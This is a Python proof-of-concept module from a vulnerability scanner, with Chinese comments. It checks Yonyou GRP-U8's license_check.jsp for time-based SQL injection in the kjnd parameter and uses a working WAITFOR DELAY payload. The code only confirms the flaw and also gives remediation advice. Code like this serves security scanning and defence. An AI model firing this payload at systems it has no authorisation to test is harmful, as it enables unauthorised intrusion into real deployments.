"""用友 GRP-U8 license_check.jsp SQL 注入漏洞 POC

漏洞说明:
    用友 GRP-U8 的 /u8qx/license_check.jsp 接口 kjnd 参数存在 SQL 注入漏洞，
    攻击者可通过构造恶意参数执行时间延迟注入。

参考:
    - eeeeeeeeee-code/POC: wpoc/用友OA/用友 GRP U8 license_check.jsp 存在SQL注入.md
"""

import asyncio
from modules.poc.base import BasePOC
from utils.logger import ScanResult


class YonyouGRPU8SQLiPOC(BasePOC):
    tags = ["injection", "oa", "sqli", "yonyou"]
    name = "用友 GRP-U8 license_check.jsp SQL 注入"
    severity = "high"
    category = "SQL注入"
    poc_id = "YonyouGRPU8SQLi"

    # 时间延迟验证
    DELAY_PAYLOAD = "1';WAITFOR DELAY '0:0:3'--"
    BASELINE_PAYLOAD = "1"
    DELAY_THRESHOLD = 2.5  # 秒
    TIMEOUT = 10

    async def check(self):
        base_url = self._build_url("/u8qx/license_check.jsp")

        # 1. 基线请求
        try:
            baseline_url = f"{base_url}?kjnd={self.BASELINE_PAYLOAD}"
            start = asyncio.get_event_loop().time()
            baseline_resp = await self.http.get(baseline_url, timeout=self.TIMEOUT)
            baseline_time = asyncio.get_event_loop().time() - start
        except Exception:
            return None

        if not baseline_resp or baseline_resp.get("status") != 200:
            return None

        # 2. 延迟注入请求
        try:
            delay_url = f"{base_url}?kjnd={self.DELAY_PAYLOAD}"
            start = asyncio.get_event_loop().time()
            delay_resp = await self.http.get(delay_url, timeout=self.TIMEOUT)
            delay_time = asyncio.get_event_loop().time() - start
        except asyncio.TimeoutError:
            # 超时本身也是注入成功的信号
            delay_time = self.TIMEOUT
        except Exception:
            return None

        # 验证：延迟请求耗时显著高于基线
        if delay_time - baseline_time > self.DELAY_THRESHOLD:
            self.logger.add_result(ScanResult(
                module="漏洞扫描",
                name=self.name,
                severity=self.severity,
                target=delay_url,
                detail="用友 GRP-U8 license_check.jsp 的 kjnd 参数存在 SQL 时间延迟注入漏洞。",
                evidence=f"基线请求耗时 {baseline_time:.2f}s，注入请求耗时 {delay_time:.2f}s，"
                         f"差异 {delay_time - baseline_time:.2f}s > 阈值 {self.DELAY_THRESHOLD}s",
                solution="升级用友 GRP-U8 至官方安全版本；对 kjnd 参数进行严格输入校验和参数化查询。",
                references=["https://github.com/eeeeeeeeee-code/POC"],
            ))
            return True

        return None